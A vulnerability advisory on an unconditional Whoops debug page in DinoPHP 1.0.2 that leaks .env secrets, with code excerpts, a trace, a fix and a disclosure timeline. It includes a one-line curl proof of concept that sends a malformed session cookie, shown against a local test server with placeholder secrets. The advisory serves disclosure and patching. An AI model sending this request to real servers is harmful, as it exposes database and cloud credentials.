# Unconditional Debug Error Page Leaks `.env` Secrets in DinoPHP

| Field | Value |
|---|---|
| Product | DinoPHP (`dinophp/dinophp`) |
| Repository | https://github.com/DinoPHP/DinoPHP |
| Package | https://packagist.org/packages/dinophp/dinophp |
| Affected Versions | `1.0.2` (latest release, commit `6108e27`) for `.env` secret disclosure; `1.0.1` also enables the debug handler unconditionally without loading `.env` (exposing paths, `$_SERVER` data, and source code) |
| Status | Unpatched (repository archived on 2026-12-15) |
| CVE | Pending |
| Component | `src/Exception/Whoops.php` (`Whoops::handle()`), called from `src/Bootstrap/App.php` (`App::run()`) |
| CWE | CWE-209 (Generation of Error Message Containing Sensitive Information); related: CWE-489 (Active Debug Code) |
| Severity | High — CVSS 3.1 **7.5** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`) |
| Attack Vector | Remote, unauthenticated, no user interaction |
| Reporter | Pakin Kornthamonphokin |
| Disclosure Date | 2026-12-20 |

## Summary

DinoPHP registers the Whoops `PrettyPageHandler` unconditionally on every request. Neither `APP_DEBUG` nor `APP_ENV` is checked anywhere in the framework (those keys exist only in `public/.env.example`), so the full debug page is rendered even in production. That page prints the "Environment Variables" table containing every value loaded from `public/.env` (application key, database password, mail and cloud credentials), the `$_SERVER` table, absolute filesystem paths, and source code of files in the stack trace.

An unauthenticated attacker can trigger this page on a **default installation** with a single request because `Session::start()` runs on every request and PHP emits a warning when given a malformed session cookie, which Whoops intercepts and renders as the debug page.

## Affected Code

`src/Exception/Whoops.php`, lines 8-12:

```php
public static function handle() {
    $whoops = new \Whoops\Run;
    $whoops->pushHandler(new \Whoops\Handler\PrettyPageHandler);
    $whoops->register();
}
```

`src/Bootstrap/App.php`, lines 26-37 (runs for every request):

```php
public static function run() {
	header('X-Powered-By: DinoPHP');
	// Register whoops
	Whoops::handle();
	// Start session
	Session::start();
	...
```

`src/Session/Session.php`, lines 17-21:

```php
public static function start() {
	if (! session_id()) {
		ini_set('session.use_only_cookies', 1);
		session_start();
	}
}
```

`public/index.php`, lines 28-29 load `public/.env` into `$_ENV` / `$_SERVER` using `phpdotenv` before the application starts.

## Source-to-Sink Trace

1. **Source:** HTTP request header `Cookie: PHPSESSID=!!!` (any character outside `A-Z a-z 0-9 , -`, or an over-long value).
2. `App::run()` registers Whoops (`App.php:31`), then calls `Session::start()` (`App.php:34`).
3. `session_start()` (`Session.php:20`) emits `E_WARNING`: `"Session ID is too long or contains illegal characters"`.
4. Whoops converts the warning into `Whoops\Exception\ErrorException` and passes it to `PrettyPageHandler`.
5. **Sink:** `PrettyPageHandler` renders an HTTP `500` HTML page including the "Environment Variables" and "Server/Request Data" tables along with source frames. No configuration option disables it.

Any other uncaught error or warning in the application reaches the same page.

## Proof of Concept

Environment: DinoPHP `1.0.2` (extracted via `git archive` of tag `1.0.2`, commit `6108e27`) with `composer install` from the shipped lock file, PHP `8.0.30` + Apache `2.4` using stock `php.ini-production` (`display_errors=Off`), served from `/dinophp/public/`. `public/.env` uses the shipped `.env.example` populated with production-style values:

```ini
APP_ENV=production
APP_KEY=base64:pocAppKeyDoNotUse123=
APP_DEBUG=false
DB_PASSWORD=S3cretDbPass!
POC_CANARY_SECRET=canary-7f3a91c2
```

Single unauthenticated request against the default home route:

```text
$ curl -s -i -H 'Cookie: PHPSESSID=!!!' [http://127.0.0.1:8090/dinophp/public/](http://127.0.0.1:8090/dinophp/public/)
HTTP/1.1 500 Internal Server Error
...
Whoops\Exception\ErrorException: session_start(): Session ID is too long or contains illegal characters.
Only the A-Z, a-z, 0-9, "-", and "," characters are allowed in file /var/www/dinophp/src/Session/Session.php on line 20
```

Values extracted from the "Environment Variables" table in that response:

```text
APP_ENV            production
APP_KEY            base64:pocAppKeyDoNotUse123=
APP_DEBUG          false
DB_USERNAME        root
DB_PASSWORD        S3cretDbPass!
POC_CANARY_SECRET  canary-7f3a91c2
DOCUMENT_ROOT      /var/www
SERVER_SOFTWARE    Apache/2.4.56 (Debian)
```

The debug page is returned despite `APP_DEBUG=false` and `display_errors=Off`. A normal request without the malformed cookie returns HTTP `200` with no debug output, confirming the cookie alone triggers the disclosure.

## Impact

A remote unauthenticated attacker can retrieve every secret stored in `.env` (database credentials, application key, mail, AWS, and Pusher keys as defined in `.env.example`), absolute filesystem paths, server software and versions, and framework/application source code. These credentials typically enable direct compromise of the database and connected cloud services.

## Recommended Fix

Register `PrettyPageHandler` only when debug mode is explicitly enabled (and not in production), and return a generic error response otherwise:

```php
namespace DinoPHP\Exception;

class Whoops {
    private function __construct() {}

    public static function handle() {
        $env = $_ENV['APP_ENV'] ?? $_SERVER['APP_ENV'] ?? 'production';
        $debug = ($env !== 'production') && filter_var(
            $_ENV['APP_DEBUG'] ?? $_SERVER['APP_DEBUG'] ?? 'false',
            FILTER_VALIDATE_BOOLEAN
        );

        $whoops = new \Whoops\Run;
        if ($debug) {
            $handler = new \Whoops\Handler\PrettyPageHandler;
            // Never print secrets, even in debug mode
            foreach (array_keys($_ENV) as $key) {
                $handler->blacklist('_ENV', $key);
                $handler->blacklist('_SERVER', $key);
            }
            $whoops->pushHandler($handler);
        } else {
            $whoops->pushHandler(function () {
                http_response_code(500);
                echo 'Internal Server Error';
                return \Whoops\Handler\Handler::QUIT;
            });
        }
        $whoops->register();
    }
}
```

Additionally, set defaults in `.env.example` to `APP_DEBUG=false` and `APP_ENV=production`. Separately, `Session::start()` can prevent the warning by validating the incoming session ID format or enabling `session.use_strict_mode=1` before calling `session_start()`.

*(If local setups require `APP_DEBUG=true` without changing `APP_ENV`, remove the `$env !== 'production'` guard while keeping `APP_DEBUG=false` as the default.)*

## Disclosure Timeline

- **2026-12-08 21:27 UTC (`2026-12-09 04:27 ICT`):** Reported a separate critical vulnerability (`01-auth-helper-cookie-authentication-bypass.md`) to the maintainer via email and reached out on the repository.
- **2026-12-15 08:30 UTC (`2026-12-15 15:30 ICT`):** Sent a final follow-up on the initial report.
- **2026-12-15:** Repository owner archived `DinoPHP/DinoPHP` as read-only without replying or releasing a patch. Because the project was archived, this finding was not sent as a separate email notification.
- **2026-12-20:** Published this advisory in unpatched status.

## References

- https://github.com/DinoPHP/DinoPHP
- https://packagist.org/packages/dinophp/dinophp
- [01-auth-helper-cookie-authentication-bypass.md](./01-auth-helper-cookie-authentication-bypass.md)